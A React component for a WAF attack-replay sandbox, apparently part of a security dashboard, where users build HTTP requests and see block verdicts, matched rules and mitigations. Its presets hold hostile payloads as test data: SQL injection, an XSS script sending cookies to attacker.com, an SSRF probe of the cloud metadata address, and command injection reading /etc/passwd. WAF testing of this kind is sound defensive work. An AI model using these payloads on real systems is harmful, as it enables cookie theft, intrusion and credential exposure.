import React, { useState, useEffect } from 'react';
import {
  Play,
  CheckCircle,
  XCircle,
  Shield,
  Send,
  Code,
  AlertTriangle,
} from 'lucide-react';
import { LogEvent, ReplayRequest, ReplayResult } from '../types';
import { api } from '../services/api';

interface AttackReplayProps {
  initialEvent?: LogEvent | null;
  onSimulateDone?: () => void;
}

export const AttackReplay: React.FC<AttackReplayProps> = ({
  initialEvent,
  onSimulateDone,
}) => {
  const [method, setMethod] = useState<'GET' | 'POST' | 'PUT' | 'DELETE'>('POST');
  const [uri, setUri] = useState('/api/v1/auth/login');
  const [clientIp, setClientIp] = useState('185.220.101.5');
  const [headersText, setHeadersText] = useState('User-Agent: Mozilla/5.0\nContent-Type: application/json');
  const [bodyText, setBodyText] = useState('{"username":"admin\' OR 1=1--","password":"123"}');

  const [result, setResult] = useState<ReplayResult | null>(null);
  const [isLoading, setIsLoading] = useState(false);
  const [error, setError] = useState<string | null>(null);

  useEffect(() => {
    if (initialEvent) {
      setMethod(initialEvent.method as any);
      setUri(initialEvent.uri + (initialEvent.queryString ? '?' + initialEvent.queryString : ''));
      setClientIp(initialEvent.clientIp);
      setHeadersText(
        Object.entries(initialEvent.headers)
          .map(([k, v]) => `${k}: ${v}`)
          .join('\n')
      );
      setBodyText(initialEvent.requestBody || '');
      setError(null);
    }
  }, [initialEvent]);

  const handleRunReplay = async () => {
    setIsLoading(true);
    setError(null);

    // Parse headers string into object
    const headersObj: Record<string, string> = {};
    headersText.split('\n').forEach((line) => {
      const parts = line.split(':');
      if (parts.length >= 2) {
        headersObj[parts[0].trim()] = parts.slice(1).join(':').trim();
      }
    });

    const request: ReplayRequest = {
      method,
      uri,
      headers: headersObj,
      body: bodyText,
      clientIp,
    };

    try {
      const replayRes = await api.replayAttack(request);
      setResult(replayRes);
      if (onSimulateDone) onSimulateDone();
    } catch (err) {
      console.error(err);
      setError(
        err instanceof Error
          ? err.message
          : 'The WAF evaluation engine failed to process the request.'
      );
    } finally {
      setIsLoading(false);
    }
  };

  const handleLoadPreset = (presetName: string) => {
    setError(null);
    switch (presetName) {
      case 'sqli':
        setMethod('POST');
        setUri('/api/v1/auth/login');
        setBodyText('{"username":"admin\' OR 1=1--","password":"password123"}');
        break;
      case 'xss':
        setMethod('GET');
        setUri('/search?q=%3Cscript%3Efetch(%27http://attacker.com/steal?c=%27%2Bdocument.cookie)%3C/script%3E');
        setBodyText('');
        break;
      case 'ssrf':
        setMethod('POST');
        setUri('/api/v1/webhook');
        setBodyText('{"callback_url":"http://169.254.169.254/latest/meta-data/"}');
        break;
      case 'rce':
        setMethod('POST');
        setUri('/tools/ping');
        setBodyText('ip=127.0.0.1%20%3B%20cat%20%2Fetc%2Fpasswd');
        break;
      case 'benign':
        setMethod('GET');
        setUri('/api/v1/products?category=electronics');
        setBodyText('');
        break;
    }
  };

  const presetButtons: { id: string; label: string; color: string }[] = [
    { id: 'sqli', label: 'Load SQLi Preset', color: 'text-red-400' },
    { id: 'xss', label: 'Load XSS Preset', color: 'text-blue-400' },
    { id: 'ssrf', label: 'Load SSRF Preset', color: 'text-pink-400' },
    { id: 'rce', label: 'Load RCE Preset', color: 'text-amber-400' },
    { id: 'benign', label: 'Load Benign Preset', color: 'text-green-400' },
  ];

  return (
    <div className="space-y-6 font-mono">
      {/* Header Banner */}
      <div className="bg-surface border border-gray-800 rounded-xl p-5 shadow-sm flex flex-col sm:flex-row items-center justify-between gap-4">
        <div>
          <h2 className="text-base font-bold text-white flex items-center gap-2">
            <Play className="w-5 h-5 text-amber-500" />
            WAF Attack Replay & Rule Evaluation Sandbox
          </h2>
          <p className="text-sm text-gray-300 font-sans mt-0.5">
            Craft, inject, and evaluate custom HTTP attack payloads against the SentinelWatch WAF engine
          </p>
        </div>

        {/* Preset Buttons */}
        <div className="flex flex-wrap gap-2 text-xs sm:text-sm">
          {presetButtons.map((preset) => (
            <button
              key={preset.id}
              onClick={() => handleLoadPreset(preset.id)}
              className={`px-2.5 py-1.5 bg-bg hover:bg-gray-800 ${preset.color} border border-gray-800 rounded-lg text-xs font-bold transition-all`}
            >
              {preset.label}
            </button>
          ))}
        </div>
      </div>

      <div className="grid grid-cols-1 lg:grid-cols-2 gap-6">
        {/* Left Column: HTTP Request Builder */}
        <div className="bg-surface border border-gray-800 rounded-xl p-5 space-y-4 shadow-sm">
          <h3 className="text-sm font-bold text-gray-300 uppercase tracking-widest flex items-center gap-2">
            <Code className="w-5 h-5 text-blue-400" />
            Custom HTTP Request Builder
          </h3>

          <div className="space-y-4 text-sm">
            {/* Method & URI */}
            <div className="grid grid-cols-4 gap-3">
              <select
                value={method}
                onChange={(e) => setMethod(e.target.value as 'GET' | 'POST' | 'PUT' | 'DELETE')}
                aria-label="HTTP method"
                className="col-span-1 bg-bg border border-gray-800 rounded-lg p-2.5 text-amber-400 font-bold focus:outline-none focus:border-blue-500 text-sm"
              >
                <option value="GET">GET</option>
                <option value="POST">POST</option>
                <option value="PUT">PUT</option>
                <option value="DELETE">DELETE</option>
              </select>

              <input
                type="text"
                value={uri}
                onChange={(e) => setUri(e.target.value)}
                placeholder="/api/v1/endpoint"
                aria-label="Request URI path"
                className="col-span-3 bg-bg border border-gray-800 rounded-lg p-2.5 text-gray-100 focus:outline-none focus:border-blue-500 text-sm font-semibold"
              />
            </div>

            {/* Client IP */}
            <div>
              <label htmlFor="replay-client-ip" className="text-xs text-gray-400 block mb-1 uppercase font-bold">
                Source Client IP
              </label>
              <input
                id="replay-client-ip"
                type="text"
                value={clientIp}
                onChange={(e) => setClientIp(e.target.value)}
                className="w-full bg-bg border border-gray-800 rounded-lg p-2.5 text-blue-400 font-bold focus:outline-none focus:border-blue-500 text-sm"
              />
            </div>

            {/* Headers */}
            <div>
              <label htmlFor="replay-headers" className="text-xs text-gray-400 block mb-1 uppercase font-bold">
                HTTP Headers (Key: Value)
              </label>
              <textarea
                id="replay-headers"
                rows={3}
                value={headersText}
                onChange={(e) => setHeadersText(e.target.value)}
                className="w-full bg-bg border border-gray-800 rounded-lg p-2.5 text-gray-200 focus:outline-none focus:border-blue-500 text-xs sm:text-sm font-mono leading-relaxed"
              />
            </div>

            {/* Request Body */}
            <div>
              <label htmlFor="replay-body" className="text-xs text-gray-400 block mb-1 uppercase font-bold">
                Request Body Payload
              </label>
              <textarea
                id="replay-body"
                rows={4}
                value={bodyText}
                onChange={(e) => setBodyText(e.target.value)}
                placeholder='{"param":"value"}'
                className="w-full bg-bg border border-gray-800 rounded-lg p-2.5 text-amber-300 focus:outline-none focus:border-blue-500 text-xs sm:text-sm font-mono leading-relaxed"
              />
            </div>

            {/* Submit Button */}
            <button
              onClick={handleRunReplay}
              disabled={isLoading}
              aria-busy={isLoading}
              className="w-full py-3 bg-blue-600 hover:bg-blue-500 text-white rounded-lg text-sm font-bold shadow-md transition-all flex items-center justify-center gap-2 active:scale-98 disabled:opacity-60 disabled:cursor-not-allowed"
            >
              <Send className={`w-4 h-4 ${isLoading ? 'animate-spin' : ''}`} />
              {isLoading ? 'Evaluating WAF Core Rules...' : 'Execute Request in WAF Sandbox'}
            </button>

            {/* Error Banner */}
            {error && (
              <div
                role="alert"
                className="p-3 bg-red-950/60 border border-red-700/60 rounded-lg text-xs text-red-300 flex items-start gap-2"
              >
                <AlertTriangle className="w-4 h-4 shrink-0 mt-0.5" />
                <span>{error}</span>
              </div>
            )}
          </div>
        </div>

        {/* Right Column: WAF Evaluation Verdict */}
        <div className="bg-surface border border-gray-800 rounded-xl p-5 space-y-4 shadow-sm flex flex-col justify-between">
          <div className="space-y-4">
            <h3 className="text-sm font-bold text-gray-300 uppercase tracking-widest flex items-center gap-2">
              <Shield className="w-5 h-5 text-green-400" />
              WAF Sandbox Response Verdict
            </h3>

            {!result ? (
              <div className="p-12 text-center text-gray-400 text-sm font-sans space-y-2">
                <Play className="w-8 h-8 text-gray-500 mx-auto" />
                <p>Configure a request on the left and click "Execute Request" to test WAF rules.</p>
              </div>
            ) : (
              <div className="space-y-4" aria-live="polite">
                {/* Status Banner */}
                <div
                  className={`p-4 rounded-xl border flex items-center justify-between ${
                    result.blocked
                      ? 'bg-red-950/80 border-red-500/50 text-red-100'
                      : 'bg-emerald-950/80 border-emerald-500/50 text-emerald-100'
                  }`}
                >
                  <div className="flex items-center gap-3">
                    {result.blocked ? (
                      <XCircle className="w-7 h-7 text-red-400 shrink-0" />
                    ) : (
                      <CheckCircle className="w-7 h-7 text-emerald-400 shrink-0" />
                    )}
                    <div>
                      <div className="font-bold text-base">
                        {result.blocked ? '403 FORBIDDEN - BLOCKED BY WAF' : '200 OK - REQUEST ALLOWED'}
                      </div>
                      <div className="text-xs sm:text-sm opacity-90 font-mono mt-0.5">
                        Category: {result.attackCategory} • Latency: {result.executionTimeMs}ms
                      </div>
                    </div>
                  </div>

                  <span className="text-sm font-bold bg-black/50 px-3 py-1.5 rounded-lg border border-white/10 font-mono">
                    Risk {result.riskScore}/100
                  </span>
                </div>

                {/* Triggered Rules List */}
                <div className="space-y-2">
                  <span className="text-xs text-gray-400 uppercase block font-bold">
                    Matched CRS Rules ({result.matchedRules.length})
                  </span>
                  {result.matchedRules.length === 0 ? (
                    <div className="p-3 bg-bg border border-gray-800 rounded-lg text-sm text-gray-300">
                      No security rules matched. Request passed safely.
                    </div>
                  ) : (
                    result.matchedRules.map((rule) => (
                      <div
                        key={rule.ruleId}
                        className="p-3 bg-bg border border-red-900/50 rounded-lg text-sm space-y-1.5"
                      >
                        <div className="flex items-center justify-between">
                          <span className="text-red-400 font-bold">
                            [{rule.ruleId}] {rule.ruleMessage}
                          </span>
                          <span className="text-xs bg-red-900/40 text-red-300 px-2 py-0.5 rounded font-bold uppercase">
                            {rule.severity}
                          </span>
                        </div>
                        {rule.attackType && (
                          <div className="text-xs text-gray-300">
                            <span className="text-gray-500 uppercase font-bold">Attack Type:</span>{' '}
                            {rule.attackType}
                          </div>
                        )}
                        {rule.patternMatched && (
                          <div className="text-xs text-amber-300 bg-black/50 p-2 rounded-md font-mono">
                            Pattern Match: <code>{rule.patternMatched}</code>
                          </div>
                        )}
                        <div className="flex flex-wrap gap-2 text-xs">
                          {rule.mitreTechnique && (
                            <span className="text-purple-300/90 border border-purple-800/50 px-1.5 py-0.5 rounded font-mono">
                              MITRE {rule.mitreTechnique} · {rule.mitreName}
                            </span>
                          )}
                          {rule.confidenceScore != null && (
                            <span className="text-blue-300/90 border border-blue-800/50 px-1.5 py-0.5 rounded font-mono">
                              Confidence {rule.confidenceScore}%
                            </span>
                          )}
                        </div>
                        {rule.description && (
                          <div className="text-xs text-gray-400">{rule.description}</div>
                        )}
                        {rule.mitigation && (
                          <div className="text-xs text-emerald-300/80 bg-emerald-950/30 border border-emerald-800/40 rounded-md p-2">
                            <span className="text-emerald-400/90 uppercase font-bold">
                              Mitigation:
                            </span>{' '}
                            {rule.mitigation}
                          </div>
                        )}
                      </div>
                    ))
                  )}
                </div>

                {/* Simulated Response Body */}
                <div className="space-y-1.5">
                  <span className="text-xs text-gray-400 uppercase block font-bold">
                    Simulated Server HTTP Response
                  </span>
                  <pre className="p-3.5 bg-bg border border-gray-800 rounded-lg text-xs sm:text-sm text-gray-200 max-h-40 overflow-y-auto whitespace-pre-wrap leading-relaxed font-mono">
                    {result.simulatedResponseBody}
                  </pre>
                </div>
              </div>
            )}
          </div>
        </div>
      </div>
    </div>
  );
};
